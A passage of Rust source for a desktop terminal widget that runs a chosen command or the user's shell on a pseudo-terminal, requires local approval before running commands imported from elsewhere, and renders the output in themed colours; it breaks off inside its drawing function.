//! The Terminal widget: a terminal on the desktop with a command of yours always running in it
//! (btop, fastfetch, a log…), or your shell. The command runs on a pseudo-terminal of its own,
//! read by a thread; what it writes is kept by vt.rs and drawn here, letter by letter in the
//! system's fixed-width font, with lines, blocks and dots drawn as shapes so they join up.
//!
//! A command only runs once it was typed (or allowed) on this computer: a widget can come with
//! somebody's theme, a backup or a file copied from elsewhere, and what it wants to run is then
//! shown with a button, never started by itself.

use crate::draw::Painter;
use crate::wfaces::icon;
use crate::faces::{alpha, opt_col, opt_num, opt_str, Buttons, Now};
use crate::vt::{self, Cell, Screen};
use serde_json::Value;
use std::collections::{HashMap, HashSet, VecDeque};
use std::io::{Read, Write};
use std::os::fd::{AsRawFd, FromRawFd, OwnedFd};
use std::os::unix::net::UnixStream;
use std::os::unix::process::{CommandExt, ExitStatusExt};
use std::sync::atomic::{AtomicU64, AtomicUsize, Ordering};
use std::sync::{Arc, Mutex, MutexGuard, OnceLock};
use std::time::{Duration, Instant};
use tiny_skia::{Color, PixmapMut};

pub const KIND: &str = "terminal";
/// the button that lets a command from elsewhere run
pub const ALLOW: u8 = 200;
/// room round the letters, and the screen most full-screen programs need at least
const PAD: f32 = 12.0;
const LEAST: (f32, f32) = (80.0, 24.0);
const PX: f32 = 13.0;

/// told which widget has something new to show
pub static WAKE: OnceLock<Mutex<calloop::channel::Sender<String>>> = OnceLock::new();
static ALL: Mutex<Option<HashMap<String, Arc<Term>>>> = Mutex::new(None);
/// the widget that's typed in
static TYPED: Mutex<Option<String>> = Mutex::new(None);
fn lock<T>(m: &Mutex<T>) -> MutexGuard<'_, T> { m.lock().unwrap_or_else(|e| e.into_inner()) }

// ── its settings ──

/// how long until it's run again, seconds (its choices)
const EVERY: &[(&str, &str)] = &[("2", "2 seconds"), ("5", "5 seconds"), ("10", "10 seconds"), ("30", "30 seconds"), ("60", "1 minute"), ("300", "5 minutes"), ("900", "15 minutes"), ("3600", "1 hour")];

pub fn options(opts: &Value) -> Vec<crate::wspec::Opt> {
    use crate::wspec::{ch, col, dd, head, o, sl, tg, Ctl};
    let mut v = vec![head("Command"), o("command", "What it runs (empty: your shell)", Ctl::Text(String::new())),
        dd("ends", "When it ends", "keep", &[("keep", "What it wrote stays"), ("again", "It runs again")])];
    if opt_str(opts, "ends", "keep") == "again" { v.push(dd("every", "Again after", "60", EVERY)); }
    v.push(tg("typing", "Click it to type in it", true));
    v.push(head("Letters"));
    v.push(o("font", "Font", Ctl::Font));
    v.push(ch("sizing", "Text size", "auto", &[("auto", "Fits by itself"), ("own", "My own")]));
    if opt_str(opts, "sizing", "auto") == "own" { v.push(sl("px", "Size", PX as f64, 6.0, 40.0, 0.5)); }
    v.push(dd("colours", "Colours", "theme", &[("theme", "The theme's"), ("classic", "A terminal's usual ones"), ("one", "One colour for all")]));
    v.push(col("mainColor", "Text colour"));
    v.push(tg("through", "Show the card through the program's own background", true));
    v.push(head("Widget"));
    v
}

#[derive(Clone, PartialEq, Debug)]
struct Want { command: String, again: Option<u64> }
fn want(opts: &Value) -> Want {
    let command = opt_str(opts, "command", "").trim().to_string();
    // (your shell, left with `exit` or Ctrl+D: a new one, there's nothing to look at in the old)
    let again = if command.is_empty() { Some(1) } else { (opt_str(opts, "ends", "keep") == "again").then(|| opt_num(opts, "every", 60.0).clamp(1.0, 86400.0) as u64) };
    Want { command, again }
}
pub fn types(opts: &Value) -> bool { opts["typing"].as_bool() != Some(false) }

// ── what may run ──

fn allowed_file() -> std::path::PathBuf { std::path::PathBuf::from(crate::makepal::state_dir()).join("widget-commands.json") }
static ALLOWED: Mutex<Option<HashSet<String>>> = Mutex::new(None);
/// typed or allowed on this computer (nothing: your own shell, always)
pub fn allowed(command: &str) -> bool {
    let c = command.trim();
    c.is_empty() || lock(&ALLOWED).get_or_insert_with(|| std::fs::read(allowed_file()).ok().and_then(|b| serde_json::from_slice(&b).ok()).unwrap_or_default()).contains(c)
}
/// typed in the widget editor, or its button pressed
pub fn allow(command: &str) {
    let c = command.trim();
    if c.is_empty() || allowed(c) { return; }
    let mut a = lock(&ALLOWED);
    let l = a.get_or_insert_with(Default::default);
    l.insert(c.to_string());
    let mut out: Vec<&String> = l.iter().collect();
    out.sort();
    let f = allowed_file();
    let Ok(text) = serde_json::to_string_pretty(&out) else { return };
    if let Some(d) = f.parent() { let _ = std::fs::create_dir_all(d); }
    // (yours to read only: a command can have more in it than others should see)
    use std::os::unix::fs::OpenOptionsExt;
    let new = f.with_extension("new");
    let _ = std::fs::remove_file(&new);
    let done = std::fs::OpenOptions::new().write(true).create_new(true).mode(0o600).open(&new).and_then(|mut o| o.write_all(text.as_bytes()));
    if done.is_ok() { let _ = std::fs::rename(&new, &f); }
}

// ── running it ──

enum Msg { Type(Vec<u8>), Size(usize, usize), Again, Stop }
#[derive(Clone, Copy, PartialEq, Debug)]
enum Is { Waiting, Running, Ended(i32) }

struct Term {
    id: String, want: Want,
    screen: Mutex<Screen>, is: Mutex<Is>,
    /// moves on with each new picture
    pic: AtomicU64,
    /// lines looked back
    up: AtomicUsize,
    size: Mutex<(usize, usize)>,
    /// how big a screen what it wrote needs (one that ends): the letters are made small enough
    need: Mutex<(usize, usize)>,
    said: Mutex<VecDeque<Msg>>, poke: UnixStream,
}

impl Term {
    fn say(&self, m: Msg) { lock(&self.said).push_back(m); let _ = (&self.poke).write(&[1]); }
    fn tell(&self) {
        self.pic.fetch_add(1, Ordering::Relaxed);
        if let Some(w) = WAKE.get() { let _ = lock(w).send(self.id.clone()); }
    }
}

/// this widget's command running, as its settings are now (started once its size is known: fit)
pub fn start(id: &str, opts: &Value) {
    // (a profile tried on for its picture runs nothing)
    if crate::settings::rehearsing() || std::env::var_os("MONOLITH_LOOK").is_some() { return; }
    let w = want(opts);
    let mut all = lock(&ALL);
    let all = all.get_or_insert_with(Default::default);
    if all.get(id).is_some_and(|t| t.want == w) { return; }
    if let Some(t) = all.remove(id) { t.say(Msg::Stop); }
    if !allowed(&w.command) { return; }
    let Ok((a, b)) = UnixStream::pair() else { return };
    let _ = a.set_nonblocking(true);
    let _ = b.set_nonblocking(true);
    let t = Arc::new(Term { id: id.to_string(), want: w, screen: Mutex::new(Screen::new(80, 24)), is: Mutex::new(Is::Waiting), pic: AtomicU64::new(0), up: AtomicUsize::new(0), size: Mutex::new((0, 0)), need: Mutex::new((0, 0)), said: Default::default(), poke: a });
    let mine = t.clone();
    if std::thread::Builder::new().name("terminal".into()).spawn(move || run(&mine, b)).is_ok() { all.insert(id.to_string(), t); }
}

/// the widgets there are now: a command whose widget is gone is ended
pub fn keep(ids: &HashSet<String>) {
    if let Some(all) = lock(&ALL).as_mut() { all.retain(|id, t| { let k = ids.contains(id); if !k { t.say(Msg::Stop); } k }); }
}

fn of(id: &str) -> Option<Arc<Term>> { lock(&ALL).as_ref()?.get(id).cloned() }

/// what it shows now, in short
pub fn stamp(id: &str) -> String {
    let t = of(id);
    format!("tm|{:?}|{}", t.map(|t| (t.pic.load(Ordering::Relaxed), Arc::as_ptr(&t) as usize, t.up.load(Ordering::Relaxed))), lock(&TYPED).as_deref() == Some(id))
}

/// a program on a terminal of its own
struct Kid { child: std::process::Child, tty: std::fs::File, out: VecDeque<u8>, born: Instant }

fn winsize(cols: usize, rows: usize) -> libc::winsize { libc::winsize { ws_row: rows as u16, ws_col: cols as u16, ws_xpixel: 0, ws_ypixel: 0 } }

/// a pseudo-terminal: the shell's end and the program's
fn pty(cols: usize, rows: usize) -> std::io::Result<(OwnedFd, OwnedFd)> {
    static ONE: Mutex<()> = Mutex::new(());
    let _one = lock(&ONE);
    let bad = || Err(std::io::Error::last_os_error());
    unsafe {
        let m = libc::posix_openpt(libc::O_RDWR | libc::O_NOCTTY);
        if m < 0 { return bad(); }
        let m = OwnedFd::from_raw_fd(m);
        // (nothing else the shell starts gets hold of it: the program wouldn't hear when it's shut)
        libc::fcntl(m.as_raw_fd(), libc::F_SETFD, libc::FD_CLOEXEC);
        if libc::grantpt(m.as_raw_fd()) != 0 || libc::unlockpt(m.as_raw_fd()) != 0 { return bad(); }
        let name = libc::ptsname(m.as_raw_fd());
        if name.is_null() { return bad(); }
        let s = libc::open(name, libc::O_RDWR | libc::O_NOCTTY | libc::O_CLOEXEC);
        if s < 0 { return bad(); }
        let s = OwnedFd::from_raw_fd(s);
        let ws = winsize(cols, rows);
        libc::ioctl(m.as_raw_fd(), libc::TIOCSWINSZ as _, &ws);
        libc::fcntl(m.as_raw_fd(), libc::F_SETFL, libc::fcntl(m.as_raw_fd(), libc::F_GETFL) | libc::O_NONBLOCK);
        Ok((m, s))
    }
}

fn spawn(command: &str, cols: usize, rows: usize) -> std::io::Result<Kid> {
    let (m, s) = pty(cols, rows)?;
    let argv = if command.is_empty() { vec![crate::runcmd::own_shell(), "-i".into()] } else { crate::runcmd::argv(command) };
    let mut c = std::process::Command::new(&argv[0]);
    c.args(&argv[1..]).stdin(s.try_clone()?).stdout(s.try_clone()?).stderr(s);
    // (what another terminal said of itself isn't true here)
    for k in ["TERM_PROGRAM_VERSION", "KITTY_WINDOW_ID", "KITTY_PID", "KITTY_PUBLIC_KEY", "KITTY_LISTEN_ON", "KITTY_INSTALLATION_DIR", "ALACRITTY_WINDOW_ID", "ALACRITTY_LOG", "ALACRITTY_SOCKET", "WEZTERM_PANE", "WEZTERM_EXECUTABLE", "GHOSTTY_RESOURCES_DIR",
        "KONSOLE_VERSION", "VTE_VERSION", "WINDOWID", "TMUX", "TMUX_PANE", "STY", "LINES", "COLUMNS", "NO_COLOR", "TERMINFO"] { c.env_remove(k); }
    c.env("TERM", "xterm-256color").env("COLORTERM", "truecolor").env("TERM_PROGRAM", "Monolith").envs(crate::winlook::bedrock_cursor_env());
    if let Some(h) = std::env::var_os("HOME").filter(|h| std::path::Path::new(h).is_dir()) { c.current_dir(h); }
    unsafe {
        c.pre_exec(|| {
            // (this terminal its own: Ctrl+C reaches it, and it's told when the widget goes)
            if libc::setsid() < 0 || libc::ioctl(0, libc::TIOCSCTTY as _, 0) < 0 { return Err(std::io::Error::last_os_error()); }
            Ok(())
        });
    }
    let child = c.spawn()?;
    Ok(Kid { child, tty: std::fs::File::from(m), out: VecDeque::new(), born: Instant::now() })
}

impl Kid {
    /// it and what it started told to go; those that don't in a second are made to
    fn end(mut self) {
        let pid = self.child.id() as i32;
        let front = unsafe { libc::tcgetpgrp(self.tty.as_raw_fd()) };
        let send = |s: i32| unsafe { libc::kill(-pid, s); if front > 1 && front != pid { libc::kill(-front, s); } };
        send(libc::SIGHUP);
        drop(self.tty);
        for _ in 0..50 {
            if matches!(self.child.try_wait(), Ok(Some(_)) | Err(_)) { return; }
            std::thread::sleep(Duration::from_millis(20));
        }
        send(libc::SIGKILL);
        let _ = self.child.wait();
    }
}

/// how often what's written is shown at most, and how long a program may hold a picture back
const SHOW: Duration = Duration::from_millis(10);
const HELD: Duration = Duration::from_millis(150);
/// what's read of a program in that time (one that never stops writing doesn't take a whole core)
const READ: usize = 256 * 1024;

fn run(t: &Term, mut poke: UnixStream) {
    let mut kid: Option<Kid> = None;
    // (run again: the old picture stays till the new one is there)
    let mut next: Option<Screen> = None;
    let mut due: Option<Instant> = None;
    let mut shown = Instant::now() - SHOW;
    let mut news = false;
    let mut read = (Instant::now(), 0usize);
    // (made to fit twice at most: then it's one that fills whatever it's given)
    let (mut grown, mut again) = (0, false);
    let mut buf = vec![0u8; 65536];
    loop {
        // what was asked for
        let mut junk = [0u8; 64];
        while matches!(poke.read(&mut junk), Ok(n) if n > 0) {}
        let asked: Vec<Msg> = lock(&t.said).drain(..).collect();
        let mut size = None;
        for m in asked {
            match m {
                Msg::Stop => { if let Some(k) = kid.take() { k.end(); } return; }
                Msg::Type(b) => if let Some(k) = &mut kid { if k.out.len() < 1 << 20 { k.out.extend(b); } },
                Msg::Size(c, r) => size = Some((c, r)),
                Msg::Again => if kid.is_none() { due = Some(Instant::now()); },
            }
        }
        if let Some((c, r)) = size {
            let first = *lock(&t.is) == Is::Waiting;
            if let Some(k) = &kid {
                let ws = winsize(c, r);
                unsafe { libc::ioctl(k.tty.as_raw_fd(), libc::TIOCSWINSZ as _, &ws); }
            } else if first { due = Some(Instant::now()); }
            // (done already, laid out for another size: once more, when the size is settled)
            else if t.want.again.is_none() || again { due = Some(Instant::now() + Duration::from_millis(if again { 30 } else { 400 })); again = false; }
            lock(&t.screen).resize(c, r);
            if let Some(n) = &mut next { n.resize(c, r); }
            news = true;
        }
        if due.is_some_and(|d| d <= Instant::now()) && kid.is_none() {
            due = None;
            let (c, r) = *lock(&t.size);
            let own = lock(&t.screen).own;
            let mut s = Screen::new(c, r);
            s.own = own;
            match spawn(&t.want.command, c, r) {
                Ok(k) => { kid = Some(k); *lock(&t.is) = Is::Running; if lock(&t.screen).written() { next = Some(s); } else { *lock(&t.screen) = s; } }
                Err(e) => { s.feed(e.to_string().as_bytes()); *lock(&t.screen) = s; *lock(&t.is) = Is::Ended(127); news = true; if let Some(a) = t.want.again { due = Some(Instant::now() + Duration::from_secs(a.max(5))); } }
            }
        }
        // what it wrote
        let mut over = false;
        if let Some(k) = &mut kid {
            if read.0.elapsed() >= SHOW { read = (Instant::now(), 0); }
            while read.1 < READ {
                match k.tty.read(&mut buf) {
                    Ok(0) => { over = true; break; }
                    Ok(n) => {
                        read.1 += n;
                        let mut live = if next.is_none() { Some(lock(&t.screen)) } else { None };
                        let seen = live.is_some();
                        let s = match &mut live { Some(s) => &mut **s, None => next.as_mut().unwrap() };
                        let gone = s.gone;
                        s.feed(&buf[..n]);
                        // (scrolled back: the lines read there stay where they are while more are written)
                        if seen { let _ = t.up.fetch_update(Ordering::Relaxed, Ordering::Relaxed, |up| Some(s.still(up, gone))); }
                        // (one that asks and asks and never reads the answers: not kept for it without end)
                        let told = std::mem::take(&mut s.reply);
                        if k.out.len() < 1 << 20 { k.out.extend(told); }
                        news = true;
                    }
                    Err(e) if e.kind() == std::io::ErrorKind::Interrupted => {}
                    Err(e) if e.kind() == std::io::ErrorKind::WouldBlock => break,
                    // (how Linux says that nobody has the other end any more)
                    Err(_) => { over = true; break; }
                }
            }
            while !k.out.is_empty() {
                let part = k.out.as_slices().0;
                match k.tty.write(part) { Ok(n) if n > 0 => { k.out.drain(..n); } _ => break }
            }
            // (run again: its new picture once it has written it, or a quarter of a second in)
            if next.is_some() && (over || k.born.elapsed() > Duration::from_millis(250) && next.as_ref().is_some_and(|n| n.written())) { *lock(&t.screen) = next.take().unwrap(); t.up.store(0, Ordering::Relaxed); news = true; }
        }
        if over {
            let mut k = kid.take().unwrap();
            // (its terminal shut, itself perhaps still on its way out)
            let mut code = None;
            for _ in 0..100 { match k.child.try_wait() { Ok(Some(s)) => { code = Some(s.code().unwrap_or(128 + s.signal().unwrap_or(0))); break; } Ok(None) => std::thread::sleep(Duration::from_millis(10)), Err(_) => break } }
            let code = match code { Some(c) => c, None => { k.end(); 0 } };
            *lock(&t.is) = Is::Ended(code);
            news = true;
            // (wider or longer than its screen, by no more than smaller letters can make up for:
            // the letters made smaller, and it's run once more to lay itself out)
            let (w, l, alt) = { let s = lock(&t.screen); (s.wide, s.tall(), s.alt()) };
            let (c, r) = *lock(&t.size);
            if code == 0 && !alt && grown < 2 && (w > c || l > r) && w <= 170 && l <= 70 { let mut n = lock(&t.need); *n = (n.0.max(w), n.1.max(l)); grown += 1; again = true; }
            // (your shell that can't start isn't tried over and over)
            if let Some(a) = t.want.again { due = Some(Instant::now() + Duration::from_secs(if code != 0 { a.max(5) } else { a })); }
        }
        // shown, now or in a moment
        let held = kid.is_some() && lock(&t.screen).busy && shown.elapsed() < HELD;
        if news && !held && shown.elapsed() >= SHOW { news = false; shown = Instant::now(); t.tell(); }
        let mut wait: Option<Duration> = due.map(|d| d.saturating_duration_since(Instant::now()));
        let mut by = |d: Duration| wait = Some(wait.map_or(d, |w| w.min(d)));
        if news { by(if held { HELD } else { SHOW }.saturating_sub(shown.elapsed())); }
        if next.is_some() { by(Duration::from_millis(50)); }
        let full = read.1 >= READ;
        if full { by(SHOW.saturating_sub(read.0.elapsed())); }
        let mut p = vec![libc::pollfd { fd: poke.as_raw_fd(), events: libc::POLLIN, revents: 0 }];
        if let Some(k) = &kid { p.push(libc::pollfd { fd: if full { -1 } else { k.tty.as_raw_fd() }, events: libc::POLLIN | if k.out.is_empty() { 0 } else { libc::POLLOUT }, revents: 0 }); }
        let ms = wait.map_or(-1, |d| d.as_micros().div_ceil(1000).min(3_600_000) as i32);
        unsafe { libc::poll(p.as_mut_ptr(), p.len() as _, ms); }
    }
}

/// its size in letters now
fn fit(t: &Term, cols: usize, rows: usize, own: ((u8, u8, u8), (u8, u8, u8))) {
    let mut z = lock(&t.size);
    if *z == (cols, rows) { return; }
    *z = (cols, rows);
    lock(&t.screen).own = own;
    drop(z);
    t.say(Msg::Size(cols, rows));
}

// ── the pointer and the keys ──

/// a press on it: true, it takes the keyboard now. `at`: in the widget
pub fn pressed(id: &str, opts: &Value, at: (f32, f32), button: Option<u8>) -> bool {
    if button == Some(ALLOW) { allow(opt_str(opts, "command", "")); return false; }
    let Some(t) = of(id) else { return false };
    // (over, what it wrote standing there: run again)
    if matches!(*lock(&t.is), Is::Ended(_)) { t.say(Msg::Again); }
    if !types(opts) { return false; }
    mouse(&t, at, 0, true);
    mouse(&t, at, 0, false);
    true
}

fn mouse(t: &Term, at: (f32, f32), b: u8, down: bool) -> bool {
    let (on, sgr) = { let s = lock(&t.screen); (s.mouse, s.sgr_mouse) };
    if on == 0 { return false; }
    let g = lock(&GEO).as_ref().and_then(|g| g.get(&t.id).copied());
    let Some([x, y, w, h]) = g else { return false };
    let (cx, cy) = (((at.0 - x) / w).max(0.0) as usize, ((at.1 - y) / h).max(0.0) as usize);
    let (c, r) = *lock(&t.size);
    let (cx, cy) = (cx.min(c.saturating_sub(1)) + 1, cy.min(r.saturating_sub(1)) + 1);
    t.say(Msg::Type(if sgr { format!("\x1b[<{b};{cx};{cy}{}", if down { 'M' } else { 'm' }).into_bytes() } else { vec![0x1b, b'[', b'M', 32 + if down { b } else { 3 }, (32 + cx).min(255) as u8, (32 + cy).min(255) as u8] }));
    true
}

/// the wheel over it (lines, down is more): told to the program, else what went by at the top is
/// scrolled to
pub fn wheel(id: &str, opts: &Value, at: (f32, f32), lines: i32) -> bool {
    let Some(t) = of(id) else { return false };
    if lines == 0 { return false; }
    let n = lines.unsigned_abs().min(20);
    let (alt, app, on, back) = { let s = lock(&t.screen); (s.alt(), s.app_keys, s.mouse > 0, s.back.len()) };
    if types(opts) && on { for _ in 0..n.div_ceil(3) { mouse(&t, at, if lines < 0 { 64 } else { 65 }, true); } return false; }
    if alt {
        if types(opts) { t.say(Msg::Type((0..n).flat_map(|_| if app { [0x1b, b'O', if lines < 0 { b'A' } else { b'B' }] } else { [0x1b, b'[', if lines < 0 { b'A' } else { b'B' }] }).collect())); }
        return false;
    }
    let was = t.up.load(Ordering::Relaxed);
    let up = (was as i32 - lines).clamp(0, back as i32) as usize;
    t.up.store(up, Ordering::Relaxed);
    up != was
}

/// typed in from now on (None: no more)
pub fn type_in(id: Option<&str>) { *lock(&TYPED) = id.map(String::from); }

pub fn key(id: &str, sym: smithay_client_toolkit::seat::keyboard::Keysym, text: Option<&str>, mods: (bool, bool, bool)) {
    let Some(t) = of(id) else { return };
    if matches!(*lock(&t.is), Is::Ended(_)) { if text.is_some_and(|x| x == "\r") { t.say(Msg::Again); } return; }
    let app = lock(&t.screen).app_keys;
    let b = vt::key(sym, text, mods, app);
    if !b.is_empty() { t.up.store(0, Ordering::Relaxed); t.say(Msg::Type(b)); }
}

pub fn paste(id: &str, text: &str) {
    let Some(t) = of(id) else { return };
    // (nothing in it that would end the paste early or press keys)
    let clean: String = text.replace("\r\n", "\n").chars().filter(|c| !c.is_control() || matches!(c, '\n' | '\t')).map(|c| if c == '\n' { '\r' } else { c }).collect();
    let around = lock(&t.screen).paste;
    t.say(Msg::Type(if around { format!("\x1b[200~{clean}\x1b[201~") } else { clean }.into_bytes()));
}

// ── drawing it ──

/// where each one's letters are (logical: the first one's corner, one letter's size)
static GEO: Mutex<Option<HashMap<String, [f32; 4]>>> = Mutex::new(None);

type Rgb = (u8, u8, u8);
fn mix(a: Rgb, b: Rgb, k: f32) -> Rgb { let f = |x: u8, y: u8| (x as f32 + (y as f32 - x as f32) * k).round() as u8; (f(a.0, b.0), f(a.1, b.1), f(a.2, b.2)) }
fn light(c: Rgb) -> f32 {
    let f = |v: u8| { let v = v as f32 / 255.0; if v <= 0.04045 { v / 12.92 } else { ((v + 0.055) / 1.055).powf(2.4) } };
    0.2126 * f(c.0) + 0.7152 * f(c.1) + 0.0722 * f(c.2)
}
fn col(c: Rgb, a: f32) -> Color { crate::draw::c(c.0, c.1, c.2, (a * 255.0).round() as u8) }

/// the 16 colours (as the terminal's own are made from the theme: scripts/app_colours.py), the
/// text's and the background's
struct Inks { of: [Rgb; 16], text: Rgb, back: Rgb, one: bool }
fn inks(p: &Painter, o: &Value) -> Inks {
    let role = |n: &str, d: Rgb| p.colors.roles.get(n).copied().unwrap_or(d);
    let back = role("surface_container", p.colors.card);
    let dark = light(back) < 0.3;
    let own = opt_col(p, o, "mainColor", p.colors.text).to_color_u8();
    // (draw's colours have blue where red is: the picture goes to the screen that way)
    let text = (own.blue(), own.green(), own.red());
    const USUAL: [Rgb; 8] = [(0, 0, 0), (0xe0, 0x6c, 0x75), (0x98, 0xc3, 0x79), (0xe5, 0xc0, 0x7b), (0x61, 0xaf, 0xef), (0xc6, 0x78, 0xdd), (0x56, 0xb6, 0xc2), (0xdc, 0xdf, 0xe4)];
    const CLASSIC: [Rgb; 16] = [(0x2e, 0x34, 0x36), (0xcc, 0x24, 0x1d), (0x4e, 0x9a, 0x06), (0xc4, 0xa0, 0x00), (0x34, 0x65, 0xa4), (0x75, 0x50, 0x7b), (0x06, 0x98, 0x9a), (0xd3, 0xd7, 0xcf),
        (0x6c, 0x70, 0x72), (0xef, 0x29, 0x29), (0x8a, 0xe2, 0x34), (0xfc, 0xe9, 0x4f), (0x72, 0x9f, 0xcf), (0xad, 0x7f, 0xa8), (0x34, 0xe2, 0xe2), (0xee, 0xee, 0xec)];
    let how = opt_str(o, "colours", "theme");
    let mut of = CLASSIC;
    if how != "classic" {
        let a = role("primary", (0x80, 0xa0, 0xff));
        for (i, c) in USUAL.iter().enumerate() { of[i] = mix(*c, a, 0.25); }
        of[0] = role("surface_container_highest", back);
        for i in 0..8 { of[i + 8] = mix(of[i], if dark { (255, 255, 255) } else { (0, 0, 0) }, 0.2); }
        of[8] = role("outline", of[8]);
        let quiet = role("on_surface_variant", text);
        of[7] = if dark { mix(quiet, text, 0.65) } else { quiet };
        if dark { of[15] = text; }
    }
    // (made for dark terminals: on a light card each is darkened until it reads)
    if !dark { for i in (1..7).chain(9..15) { of[i] = readable(of[i], back); } }
    Inks { of, text, back, one: how == "one" }
}
fn readable(c: Rgb, back: Rgb) -> Rgb {
    let b = light(back) + 0.05;
    (0..=20).map(|i| mix(c, (0, 0, 0), i as f32 * 0.05)).find(|m| b / (light(*m) + 0.05) >= 4.5).unwrap_or((0, 0, 0))
}
impl Inks {
    fn rgb(&self, c: u32, d: Rgb) -> Rgb {
        if c & vt::RGB != 0 { return ((c >> 16) as u8, (c >> 8) as u8, c as u8); }
        if c & vt::INDEX == 0 { return d; }
        let n = (c & 255) as usize;
        match n {
            0..=15 => self.of[n],
            16..=231 => { let n = n - 16; let f = |v: usize| if v == 0 { 0 } else { (55 + 40 * v) as u8 }; (f(n / 36), f(n / 6 % 6), f(n % 6)) }
            _ => { let v = (8 + 10 * (n - 232)) as u8; (v, v, v) }
        }
    }
    /// a cell's letter and what's behind it (None: the card)
    fn cell(&self, c: &Cell, over: u32) -> (Rgb, Option<Rgb>) {
        let bg = if c.bg == over { 0 } else { c.bg };
        // (a bold letter in one of the eight colours: as it is, only bolder)
        let (mut f, mut b) = (self.rgb(if self.one { 0 } else { c.fg }, self.text), if bg == 0 || self.one { None } else { Some(self.rgb(bg, self.back)) });
        if c.at & vt::REV != 0 { (f, b) = (b.unwrap_or(self.back), Some(f)); }
        if c.at & vt::DIM != 0 { f = mix(f, b.unwrap_or(self.back), 0.45); }
        if c.at & vt::HIDE != 0 { f = b.unwrap_or(self.back); }
        (f, b)
    }
}

/// what stands on it in the list of widgets, where nothing runs
fn sample(cols: usize, rows: usize) -> Screen {
    let mut s = Screen::new(cols, rows);
    s.cursor = true;
    s.feed(b"\x1b[1;32m~\x1b[0m \x1b[1;34m>\x1b[0m fastfetch\r\n\r\n");
    let logo = ["\u{2588}\u{2588}\u{2588}\u{2588}\u{2588}\u{2588}\u{2588}\u{2588}", "\u{2588}\u{2588}    \u{2588}\u{2588}", "\u{2588}\u{2588}    \u{2588}\u{2588}", "\u{2588}\u{2588}\u{2588}\u{2588}\u{2588}\u{2588}\u{2588}\u{2588}", "", ""];
    let said = [("OS", "Linux"), ("WM", "Monolith"), ("Shell", "fish"), ("CPU", "\u{2588}\u{2588}\u{2588}\u{2588}\u{2591}\u{2591}\u{2591}\u{2591} 48%"), ("Memory", "\u{2588}\u{2588}\u{2588}\u{2591}\u{2591}\u{2591}\u{2591}\u{2591} 35%"), ("", "")];
    for (l, (k, v)) in logo.iter().zip(said) { s.feed(format!("  \x1b[36m{l:<10}\x1b[0m  \x1b[1;35m{k:<8}\x1b[0m{v}\r\n").as_bytes()); }
    s.feed(b"              \x1b[41m  \x1b[42m  \x1b[43m  \x1b[44m  \x1b[45m  \x1b[46m  \x1b[0m\r\n\r\n\x1b[1;32m~\x1b[0m \x1b[1;34m>\x1b[0m ");
    s
}

pub fn paint(p: &mut Painter, pm: &mut PixmapMut, w: f32, h: f32, s: f32, n: &Now, id: &str) -> Buttons {
    crate::faces::plate(p, pm, 0.0, 0.0, w, h, s, n, crate::draw::theme_corner(80.0, 16.0));
    let command = opt_str(n.o, "command", "").trim();
    if !n.editing && !allowed(command) { return ask(p, pm, w, h, s, n, command); }
    let ink = inks(p, n.o);

    // the letters' size: the one picked, else what leaves room for 80 by 24
    // (the shell's own font when its letters are all one width, else the system's for terminals)
    let family = opt_str(n.o, "font", "");
    let own = family.is_empty() && { let mut a = |c: char| p.glyph_k(c, 100.0, 0).map_or(0.0, |g| g.0.advance_width); let (i, m) = (a('i'), a('M')); i > 0.0 && (i - m).abs() < 0.5 };
    let (k, step) = if own { (0, p.glyph_k('M', 100.0, 0).map_or(0.6, |g| g.0.advance_width / 100.0)) } else if family.is_empty() { p.mono_k() } else { let k = p.font_k(family, 0); (k, p.glyph_k('M', 100.0, k).map_or(0.6, |g| g.0.advance_width / 100.0)) };
    let (asc, desc) = p.line(100.0, k);
    let tall = ((asc - desc) / 100.0).clamp(0.9, 2.0);
    let pad = (PAD * s).round();
    let (rw, rh) = ((w - 2.0 * pad).max(1.0), (h - 2.0 * pad).max(1.0));
    let t = if n.editing { None } else { of(id) };
    let least = t.as_ref().map_or(LEAST, |t| { let z = *lock(&t.need); (LEAST.0.max(z.0 as f32), LEAST.1.max(z.1 as f32)) });
    let cell = |px: f32| ((px * step).round().max(1.0), (px * tall).round().max(1.0));
    let mut px = if opt_str(n.o, "sizing", "auto") == "own" { opt_num(n.o, "px", PX as f64).clamp(4.0, 60.0) as f32 * s } else { PX * s };
    if opt_str(n.o, "sizing", "auto") != "own" { while px > 4.5 && { let (a, b) = cell(px); rw / a < least.0 || rh / b < least.1 } { px -= 0.25; } }
    let (cw, ch) = cell(px);
    let (cols, rows) = (((rw / cw) as usize).clamp(2, vt::MOST.0), ((rh / ch) as usize).clamp(1, vt::MOST.1));
    // (what's left over: shared between its two sides)
    let (x0, y0) = (((w - cols as f32 * cw) / 2.0).floor(), ((h - rows as f32 * ch) / 2.0).floor());

    let (grid, cursor, is) = match &t {
        Some(t) => {
            fit(t, cols, rows, (ink.text, ink.back));
            lock(&GEO).get_or_insert_with(Default::default).insert(id.to_string(), [x0 / s, y0 / s, cw / s, ch / s]);
            let up = t.up.load(Ordering::Relaxed);
            let sc = lock(&t.screen);
            let is = *lock(&t.is);
            (sc.view(up), (sc.cursor && up == 0 && is == Is::Running).then_some((sc.x, sc.y)), is)
        }
        // (on the desktop, not begun yet: an empty one)
        None if !n.editing => (Vec::new(), None, Is::Waiting),
        None => { let sc = sample(cols, rows); (sc.view(0), Some((sc.x, sc.y)), Is::Running) }
    };

    // (a program that paints its own background over most of it: left out, the card is the
    // background, unless its colours were picked for one that's light where the card is dark)
    let over = if n.o["through"].as_bool() == Some(false) { 0 } else {
        let mut l: Vec<(u32, usize)> = Vec::new();
        for c in grid.iter().flatten().filter(|c| c.bg != 0 && c.at & vt::REV == 0) { match l.iter_mut().find(|x| x.0 == c.bg) { Some(x) => x.1 += 1, None => if l.len() < 64 { l.push((c.bg, 1)); } } }
        l.into_iter().max_by_key(|x| x.1).filter(|x| x.1 * 2 > cols * rows && (light(ink.rgb(x.0, ink.back)) < 0.3) == (light(ink.back) < 0.3)).map_or(0, |x| x.0)
    };

    let bold = if own { Some(5) } else if family.is_empty() { p.mono_bold() } else { None };
    let base0 = ((ch + (asc + desc) * px / 100.0) / 2.0).round();
    let thin = (px / 13.0).round().max(1.0);
    for (r, row) in grid.iter().enumerate().take(rows) {
        let y = y0 + r as f32 * ch;
        // (what's behind the letters first, a run of one colour at a time)
        let mut i = 0;
        while i < row.len().min(cols) {
            let b = ink.cell(&row[i], over).1;
            let from = i;
            while i < row.len().min(cols) && ink.cell(&row[i], over).1 == b { i += 1; }
            if let Some(b) = b { block(pm, x0 + from as f32 * cw, y, (i - from) as f32 * cw, ch, col(b, 1.0)); }
        }
        for (i, c) in row.iter().enumerate().take(cols) {
